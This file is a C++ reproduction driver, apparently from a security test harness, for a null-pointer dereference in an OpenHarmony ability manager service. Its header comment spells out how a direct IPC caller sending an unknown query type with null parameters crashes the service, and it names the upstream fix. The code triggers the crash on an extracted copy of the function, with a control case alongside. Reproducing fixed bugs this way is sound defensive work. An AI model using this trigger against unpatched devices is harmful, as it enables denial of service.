/* Reproduction driver for insight-intent query-entity null-pointer deref (CWE-476).
 *
 * Case: insight_intent_query_type_null_deref
 * Defect: foundation/ability/ability_runtime/services/abilitymgr/src/insight_intent/
 *   insight_intent_execute_manager.cpp (本地 2026-12-10 01:22 快照，修复前)
 *   L1601 CheckAndUpdateQueryEntityParam: permission + null check, no queryType validation.
 *   L1637 CheckEntityQueryable:
 *     L1647  if (queryType == "byProperty" && parameters_ == nullptr) return nullptr;
 *     L1667  if (queryType == "all") return entity;
 *     L1672  auto queryKeys = queryEntityParam.parameters_->KeySet();  // any other type
 *   A non-JS direct IPC caller sends queryType="invalid", parameters_=nullptr;
 *   className matches a queryable entity (parentClassName=="insightIntent.AppIntentEntity")
 *   -> nullptr dereference crashes AMS.
 *
 * Upstream fix 7cdf147c (2026-12-13): whitelist {"all","byProperty"} in
 * CheckAndUpdateQueryEntityParam (present in gitcode master 9e413b4d, absent in v7.0).
 *
 * Build: bash tools/harness/repro/query_entity_type/build.sh [control]
 */
#include "shim.h"

#include <cstdio>
#include <cstring>

namespace OHOS {
namespace AAFwk {
#include "extracted.inc"
}  // namespace AAFwk
}  // namespace OHOS

using namespace OHOS::AAFwk;

static OHOS::AbilityRuntime::InsightIntentEntityInfo makeEntity()
{
    OHOS::AbilityRuntime::InsightIntentEntityInfo e;
    e.entityId = "entity1";
    e.className = "com.example.TestEntity";
    e.parentClassName = "insightIntent.AppIntentEntity";  // isQueryable() == true
    e.supportedQueryProperties = {"propA", "propB"};
    return e;
}

static int run_case(bool control)
{
    ExtractInsightIntentInfo intentInfo;
    intentInfo.entities.push_back(makeEntity());

    OHOS::AppExecFwk::InsightIntentQueryEntityParam param;
    if (control) {
        param.queryType_ = "all";
        param.parameters_ = nullptr;
    } else {
        param.queryType_ = "invalid";  /* non-JS direct IPC caller supplies an unknown type */
        param.parameters_ = nullptr;
    }

    fprintf(stderr, "[run] %s queryType=%s parameters_=%p className=%s\n",
        control ? "control" : "trigger", param.queryType_.c_str(),
        static_cast<void *>(param.parameters_.get()), "com.example.TestEntity");
    fflush(stderr);

    InsightIntentExecuteManager mgr;
    auto ret = mgr.CheckEntityQueryable(intentInfo, "com.example.TestEntity", param);
    fprintf(stderr, "[run] CheckEntityQueryable returned %s\n", ret ? "entity" : "nullptr");
    return 0;
}

int main(int argc, char **argv)
{
    const bool control = (argc > 1 && strcmp(argv[1], "control") == 0);
    return run_case(control);
}
